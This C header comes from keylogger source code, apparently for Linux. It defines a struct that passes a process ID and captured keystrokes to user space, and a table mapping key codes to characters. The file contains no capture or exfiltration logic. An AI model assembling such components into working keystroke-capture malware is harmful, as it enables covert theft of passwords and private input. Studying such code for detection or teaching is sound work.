#ifndef KEYLOGGER_H
#define KEYLOGGER_H

#define MAX_MSG_SIZE 32

#include <linux/types.h>

// Structure d'événement log envoyé à l'espace utilisateur
struct log_event {
    __u32 pid;                    // PID du processus ayant généré l'entrée
    char msg[MAX_MSG_SIZE];      // Message (caractères tapés)
};

struct key_translation {
  unsigned int code;
  char normal;
  char shifted;
};

static const struct key_translation key_map[] = {
  {KEY_A, 'a', 'A'}, {KEY_B, 'b', 'B'}, {KEY_C, 'c', 'C'},
  {KEY_D, 'd', 'D'}, {KEY_E, 'e', 'E'}, {KEY_F, 'f', 'F'},
  {KEY_G, 'g', 'G'}, {KEY_H, 'h', 'H'}, {KEY_I, 'i', 'I'},
  {KEY_J, 'j', 'J'}, {KEY_K, 'k', 'K'}, {KEY_L, 'l', 'L'},
  {KEY_M, 'm', 'M'}, {KEY_N, 'n', 'N'}, {KEY_O, 'o', 'O'},
  {KEY_P, 'p', 'P'}, {KEY_Q, 'q', 'Q'}, {KEY_R, 'r', 'R'},
  {KEY_S, 's', 'S'}, {KEY_T, 't', 'T'}, {KEY_U, 'u', 'U'},
  {KEY_V, 'v', 'V'}, {KEY_W, 'w', 'W'}, {KEY_X, 'x', 'X'},
  {KEY_Y, 'y', 'Y'}, {KEY_Z, 'z', 'Z'},
  {KEY_0, '0', '0'}, {KEY_1, '1', '1'}, {KEY_2, '2', '2'},
  {KEY_3, '3', '3'}, {KEY_4, '4', '4'}, {KEY_5, '5', '5'},
  {KEY_6, '6', '6'}, {KEY_7, '7', '7'}, {KEY_8, '8', '8'},
  {KEY_9, '9', '9'},
  {KEY_COMMA, ',', ','}, {KEY_DOT, '.', '.'}, {KEY_MINUS, '-', '-'},
  {KEY_EQUAL, '=', '='}, {KEY_SPACE, ' ', ' '}
};

#endif // __KEYLOGGER_H__
